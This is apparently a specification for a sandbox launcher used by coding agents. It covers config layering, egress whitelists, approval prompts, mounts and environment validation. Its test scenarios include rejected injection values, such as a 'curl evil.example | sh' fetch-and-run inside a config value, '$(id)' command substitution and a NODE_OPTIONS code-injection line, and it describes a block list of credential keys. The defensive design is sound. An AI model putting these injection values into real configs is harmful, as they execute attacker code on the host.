# sandbox-config Specification

## Purpose

Lets each project widen the sandbox only where it needs to: which tools it gets, which hosts it can reach, whether it can reach the Docker host, and which extra host folders it sees. Neither the agent nor a cloned repository can widen the sandbox on its own.

## Requirements

### Requirement: Config is layered defaults plus an optional project file

The resolved config SHALL be the repo's default config, with the project's `.sbx/config` applied on top if that file exists. A project with no `.sbx/config` SHALL get exactly the defaults. The shipped defaults SHALL enable no tools.

#### Scenario: Project without a config

- **WHEN** `sbx` is run in a folder with no `.sbx/config` and the defaults file is as shipped
- **THEN** the container has no tools installed, uses the default whitelist, and shows no approval prompt

#### Scenario: Project narrows egress

- **WHEN** `.sbx/config` contains `deny = developers.cloudflare.com`
- **THEN** that host is absent from the container's effective whitelist, and every other default host is still present

### Requirement: Only reach-widening settings are configurable

Config SHALL carry only settings that widen what the sandbox can reach: `tools`, `allow`, `deny`, `host-network`, and `mount`, plus `version`, which selects which release of an enabled tool is installed, and `env`, which sets container environment; neither grants reach by itself. Restrictions SHALL NOT be configurable. These include the firewall's default deny, the read-only rootfs, the read-only `.git` and `.sbx`, absent credentials, and the host-only guard.

#### Scenario: Config tries to lift a restriction

- **WHEN** a config file contains a key such as `git-readonly = off`
- **THEN** the launch aborts with an unknown-key error naming the file and line

### Requirement: Config is data, never code

The launcher SHALL parse config files as `key = value` lines and SHALL NOT source or execute them. An unknown key, a malformed line, a tool with no bundle, or a value that fails validation SHALL abort the launch with a message naming the file and line.

#### Scenario: Shell in a config value

- **WHEN** a project config line reads `allow = $(curl evil.example | sh)`
- **THEN** the launch aborts with an invalid-hostname error, and nothing in the value is executed on the host

#### Scenario: Unknown tool

- **WHEN** `.sbx/config` enables a tool for which this repo has no bundle
- **THEN** the launch aborts and lists the tools that are available

### Requirement: A project config is approved before it takes effect

The launcher SHALL show what the project config changes relative to the defaults: tools, tool versions, hosts and IPv4 ranges, host-network, mounts, and environment variables. It SHALL require interactive confirmation the first time it applies a project config and whenever that config's content changes. Without a terminal it SHALL refuse rather than apply an unapproved config.

#### Scenario: Cloned repository ships a config

- **WHEN** a freshly cloned project contains `.sbx/config` that allows extra hosts or mounts a folder
- **THEN** `sbx` lists them and starts nothing until the user confirms

#### Scenario: The config changed between launches

- **WHEN** `.sbx/config` changed since it was last approved, whoever changed it
- **THEN** the next launch asks for approval again before applying it

#### Scenario: Unapproved config with no terminal

- **WHEN** a non-interactive caller (such as the ACP script) launches a project whose config is unapproved
- **THEN** the launch fails with a message telling the user to run `sbx --up` interactively once

#### Scenario: Config pins a tool version

- **WHEN** a new `.sbx/config` has `version = claude 2.1.0`
- **THEN** the approval prompt lists `claude 2.1.0` against the defaults' `latest`

#### Scenario: Config sets an environment variable

- **WHEN** a new `.sbx/config` has `env = ANTHROPIC_MODEL=claude-opus-5-5`
- **THEN** the approval prompt lists that name and value, and starts nothing until the user confirms

### Requirement: The project config is read-only inside the sandbox

When `.sbx/` exists in the workspace, it SHALL be mounted read-only inside the container, so that no process inside can modify the config that governs it.

#### Scenario: Agent tries to widen its own sandbox

- **WHEN** a process inside the container writes to `.sbx/config` or creates a file in `.sbx/`
- **THEN** the write fails with a read-only filesystem error

### Requirement: The effective whitelist is composed from config

The effective whitelist SHALL be the defaults' `allow` entries, plus the hostnames and IPv4 ranges of every enabled tool, plus the project's `allow` entries, minus its `deny` entries. A `deny` that removes an entry an enabled tool requires SHALL abort the launch.

#### Scenario: Enabling a tool brings its domains

- **WHEN** a project enables `claude` and allows nothing else
- **THEN** the effective whitelist contains the default domains plus Claude Code's API and telemetry hosts

#### Scenario: Agent whose model provider is the user's choice

- **WHEN** a project enables only `opencode` and allows nothing else
- **THEN** the effective whitelist contains the default domains plus opencode's model catalogue host and no model provider's API
- **AND** adding `allow = api.anthropic.com` (or another provider's host) is what lets opencode reach a model

#### Scenario: Denying a tool's domain

- **WHEN** a project enables `claude` and denies `api.anthropic.com`
- **THEN** the launch aborts and names the tool that requires the domain

### Requirement: Whitelist entries are hostnames or public IPv4 ranges

Every `allow` and `deny` entry, and every entry a tool bundle requires, SHALL be either a hostname or a public IPv4 address or CIDR range no wider than /16. A private, loopback, link-local, shared-address (CGNAT), or multicast range SHALL be rejected: the Docker host is reached through `host-network` only.

#### Scenario: Provider reached by address range

- **WHEN** `.sbx/config` has `allow = 203.0.113.0/24`
- **THEN** the approval prompt lists the range, and once approved, addresses in that range are reachable from inside the container

#### Scenario: Range that would reach a private network

- **WHEN** `.sbx/config` has `allow = 192.168.0.0/16`
- **THEN** the launch aborts with an error naming the file and line and the private range

#### Scenario: Range that is too wide

- **WHEN** `.sbx/config` has `allow = 8.0.0.0/8`
- **THEN** the launch aborts with an error naming the file and line and the /16 limit

### Requirement: Extra host folders are opt-in and read-only by default

A `mount = <absolute host path>[:rw]` entry SHALL bind that host folder at the same path inside the container, read-only unless `:rw` is given. The launcher SHALL refuse a path that does not exist, the root folder, a path inside the workspace's `.git` or `.sbx`, and a read-write mount of this sandbox repo, the launcher's state folder, or any ancestor of either.

#### Scenario: Read-only reference folder

- **WHEN** `.sbx/config` has `mount = /home/<user>/docs`
- **THEN** the folder is readable inside the container, and writes to it fail

#### Scenario: Mount that would let the agent rewrite the sandbox

- **WHEN** `.sbx/config` has `mount = /home/<user>:rw`, an ancestor of the sandbox repo
- **THEN** the launch aborts and names the protected path the mount would expose

### Requirement: Tool versions are selected per tool

A `version = <tool> <version>` line SHALL select the release the image installs for that tool; a tool with no such line SHALL get `latest`. The project's line for a tool SHALL replace the defaults' line for it, and a defaults line for a tool the project does not enable SHALL be ignored.

#### Scenario: No version given

- **WHEN** a project enables `claude` and has no `version` line
- **THEN** the image installs Claude Code's `latest` release

#### Scenario: Defaults pin a tool the project does not use

- **WHEN** `sbx-defaults.conf` has `version = claude 2.1.0` and a project enables only `opencode`
- **THEN** the launch proceeds, and the pin applies to every project that enables `claude` without its own `version` line

### Requirement: Invalid version lines abort the launch

A project line for a tool it does not enable, a line naming a bundle that does not accept versions, a tool given twice in one file, or a version outside `[A-Za-z0-9][A-Za-z0-9._+-]*` SHALL abort the launch naming the file and line.

#### Scenario: Pin for a tool that is not enabled

- **WHEN** `.sbx/config` has `tools = opencode` and `version = claude 2.1.0`
- **THEN** the launch aborts naming the line and saying `claude` is not enabled

#### Scenario: Pin for a bundle without versions

- **WHEN** `.sbx/config` enables `go` and has `version = go 1.26.0`
- **THEN** the launch aborts naming the line and listing the bundles that accept a version

#### Scenario: Shell in a version

- **WHEN** a line reads `version = claude $(id)`
- **THEN** the launch aborts with an invalid-version error, and nothing in the value is executed

### Requirement: The approval prompt flags an uncontained sandbox

When the resolved project config enables a tool that declares `host-socket`, the approval prompt SHALL say, in addition to the usual changes, that the container will not be contained and that the agent gets the host daemon's privileges.

#### Scenario: Config enables docker

- **WHEN** a new `.sbx/config` has `tools = claude docker`
- **THEN** the approval prompt states that the container will not be contained and that the agent gets root on the host when the host's Docker runs as root, and starts nothing until the user confirms

### Requirement: Every launch of an uncontained sandbox says so

Whenever the resolved config enables a tool that declares `host-socket`, whether through the project config or the defaults, every `sbx` launch SHALL print a warning on stderr naming the tool and saying the container is not contained. The warning SHALL NOT go to stdout.

#### Scenario: Docker enabled in the defaults

- **WHEN** `sbx-defaults.conf` enables `docker` and a project with no `.sbx/config` runs `sbx claude`
- **THEN** no approval prompt is shown, a not-contained warning naming `docker` is printed on stderr, and stdout carries only `claude`'s output

### Requirement: Config sets container environment

An `env = KEY=VALUE` line, in the defaults or a project config, SHALL set that variable for every process in the container, including `sbx <cmd>` and ACP commands. A project line for a key the defaults also set SHALL replace it. The same key given twice in one file, or a key an enabled tool's `tool.conf` also sets, SHALL abort the launch naming the file and line. The container SHALL be recreated when the effective environment changes.

#### Scenario: Per-project model

- **WHEN** `.sbx/config` has `env = ANTHROPIC_MODEL=claude-opus-5-5` and `env = CLAUDE_CODE_EFFORT_LEVEL=medium`
- **THEN** `sbx claude` and `sbx-acp.sh claude` both start Claude Code with that environment, and a second project without the lines gets neither

#### Scenario: Project overrides a defaults value

- **WHEN** the defaults have `env = FOO=1` and the project has `env = FOO=2`
- **THEN** processes in that project's container see `FOO=2`

#### Scenario: Key owned by a tool

- **WHEN** `.sbx/config` has `env = CLAUDE_CONFIG_DIR=/tmp/x` and `claude` is enabled
- **THEN** the launch aborts naming the line and the tool that sets the key

### Requirement: Environment values are validated as data

An `env` key SHALL match `[A-Z_][A-Z0-9_]*`. A value SHALL NOT contain `$`, a backtick, a newline, or a double quote. Nothing in a value SHALL be executed or expanded on the host.

#### Scenario: Shell in a value

- **WHEN** a line reads `env = FOO=$(id)`
- **THEN** the launch aborts with an invalid-value error and nothing is executed

### Requirement: Environment keys that govern the sandbox are blocked

The launcher SHALL reject any `env` key in the blocked list: variables that locate the home directory, temp and tool state, load code or libraries into bash, node or the dynamic loader, change TLS trust, steer git or Docker, or carry a credential. A key ending in `_KEY`, `_TOKEN`, `_SECRET`, `_PASSWORD` or `_CREDENTIALS` is blocked, since config is committed and the sandbox holds no credentials.

#### Scenario: Key that relocates state

- **WHEN** `.sbx/config` has `env = HOME=/tmp/h` or `env = XDG_CONFIG_HOME=/tmp/c`
- **THEN** the launch aborts naming the line and the blocked category

#### Scenario: Key that injects code

- **WHEN** `.sbx/config` has `env = NODE_OPTIONS=--require /workspace/x.js`
- **THEN** the launch aborts naming the line and the blocked category

#### Scenario: Credential in config

- **WHEN** `.sbx/config` has `env = ANTHROPIC_API_KEY=sk-example`
- **THEN** the launch aborts naming the line and saying credentials do not belong in config

#### Scenario: Ordinary key

- **WHEN** `.sbx/config` has `env = NODE_ENV=production`
- **THEN** the launch accepts it
